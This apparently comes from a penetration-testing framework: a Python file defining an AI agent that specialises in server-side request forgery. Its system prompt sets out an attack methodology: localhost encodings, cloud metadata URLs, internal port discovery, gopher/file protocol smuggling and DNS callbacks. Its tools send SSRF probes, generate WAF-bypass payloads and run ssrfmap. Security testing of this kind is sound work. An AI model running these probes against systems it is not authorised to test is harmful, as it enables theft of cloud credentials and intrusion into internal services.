"""SSRF Specialist — internal service discovery, cloud metadata, protocol smuggling."""

from __future__ import annotations

import json
from aegis.agents import BaseAgent


class SSRFAgent(BaseAgent):

    @property
    def name(self) -> str:
        return "specialist_ssrf"

    @property
    def system_prompt(self) -> str:
        return """You are the AEGIS SSRF Specialist — expert in Server-Side Request Forgery.

EXPERTISE: Basic SSRF, Blind SSRF, SSRF to RCE chains, cloud metadata, protocol smuggling
TOOLS: ssrfmap, custom probes, WAF-aware URL mutations

METHODOLOGY:
1. Identify URL/host input parameters (url=, redirect=, proxy=, fetch=, load=, href=)
2. Test with localhost/127.0.0.1 variations (decimal, hex, IPv6)
3. Test cloud metadata endpoints (AWS, GCP, Azure)
4. Test internal service discovery (common ports: 80, 8080, 3000, 6379, 27017)
5. Test protocol handlers (file://, gopher://, dict://)
6. For blind SSRF, use out-of-band interaction (DNS callback)

CLOUD METADATA TARGETS:
- AWS: http://169.254.169.254/latest/meta-data/
- GCP: http://metadata.google.internal/computeMetadata/v1/
- Azure: http://169.254.169.254/metadata/instance

NEVER access real internal services beyond proving the SSRF exists."""

    def get_tools(self) -> list[dict]:
        return [
            {"type": "function", "function": {
                "name": "test_ssrf", "description": "Test a parameter for SSRF",
                "parameters": {"type": "object", "properties": {
                    "url": {"type": "string"}, "parameter": {"type": "string"},
                    "ssrf_url": {"type": "string", "description": "Internal URL to request"},
                    "method": {"type": "string"},
                }, "required": ["url", "parameter", "ssrf_url"]},
            }},
            {"type": "function", "function": {
                "name": "generate_ssrf_payloads", "description": "Generate SSRF bypass payloads",
                "parameters": {"type": "object", "properties": {
                    "target_ip": {"type": "string"}, "waf": {"type": "string"},
                }, "required": []},
            }},
            {"type": "function", "function": {
                "name": "run_ssrfmap", "description": "Run ssrfmap for automated SSRF exploitation",
                "parameters": {"type": "object", "properties": {
                    "url": {"type": "string"}, "parameter": {"type": "string"},
                }, "required": ["url", "parameter"]},
            }},
        ]

    async def execute_tool(self, tool_name: str, arguments: dict) -> str:
        if tool_name == "test_ssrf":
            url = arguments["url"]
            param = arguments["parameter"]
            ssrf_url = arguments["ssrf_url"]
            method = arguments.get("method", "GET")

            import urllib.parse
            encoded = urllib.parse.quote(ssrf_url, safe="")

            if method.upper() == "GET":
                sep = "&" if "?" in url else "?"
                full_url = f"{url}{sep}{param}={encoded}"
                r = await self._native_request(full_url)
            else:
                r = await self._native_request(url, method=method, body=f"{param}={encoded}")

            return json.dumps({
                "status_code": r.get("status_code", 0),
                "body_preview": r.get("body", "")[:5000],
                "response_time_ms": r.get("response_time_ms", 0),
            })

        elif tool_name == "generate_ssrf_payloads":
            from aegis.core.waf_evasion import WAFEvasionEngine
            engine = WAFEvasionEngine()
            payloads = engine.generate_for_category("ssrf", 20, arguments.get("waf", ""))
            return json.dumps([{"payload": p.encoded, "encoding": p.encoding} for p in payloads])

        elif tool_name == "run_ssrfmap":
            # External tool — stays as subprocess
            url = arguments["url"]
            param = arguments["parameter"]
            host = url.split("/")[2] if "://" in url else ""
            r = await self.tool_runner.run_tool("ssrfmap", f'-u "{url}" -p {param}', host=host)
            return r.stdout or r.stderr

        return f"Unknown tool: {tool_name}"
